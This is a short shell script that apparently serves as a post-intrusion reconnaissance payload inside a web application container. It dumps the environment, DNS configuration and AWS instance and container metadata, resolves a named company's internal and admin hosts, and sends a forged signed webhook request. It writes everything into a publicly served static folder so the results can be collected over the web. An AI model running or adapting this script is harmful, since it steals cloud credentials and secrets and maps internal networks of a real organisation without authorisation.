#!/bin/sh
o=/app/.next/static/k9x.txt
: > "$o"
exec >> "$o" 2>&1
echo "START $(date -u +%s)"
id
echo "== resolv.conf"; cat /etc/resolv.conf
echo "== hosts"; cat /etc/hosts
echo "== dns"
for h in vaivai.api.softtrevo.com gateway.softtrevo.com football-api.softtrevo.com vaivai.admin.softtrevo.com central.admin.softtrevo.com softtrevo.admin.softtrevo.com vaivai.softtrevo.com internal-lottery-elastic-alb-1439225240.us-east-1.elb.amazonaws.com; do
  printf '%s ' "$h"; getent hosts "$h" || echo NO
done
echo "== meta1"
wget -T 3 -qO- http://169.254.169.254/latest/meta-data/ 2>/dev/null | head -c 300; echo
echo "== meta2"
wget -T 3 -qO- http://169.254.170.2/v2/metadata 2>/dev/null | head -c 800; echo
echo "== env"
env | sort
echo "== webhook"
wget -T 6 -S -O- --header='Content-Type: application/json' --header='x-webhook-signature: 145169e499d23b0583010dc0e868387351fa29f993d20ff27028be043aee75b6' --post-data='{}' https://vaivai.api.softtrevo.com/api/esporte/softrevo/integration/webhook 2>&1 | head -c 1200
echo
echo "== internal lottery health"
wget -T 4 -qO- http://internal-lottery-elastic-alb-1439225240.us-east-1.elb.amazonaws.com/health 2>&1 | head -c 200; echo
echo "DONE"
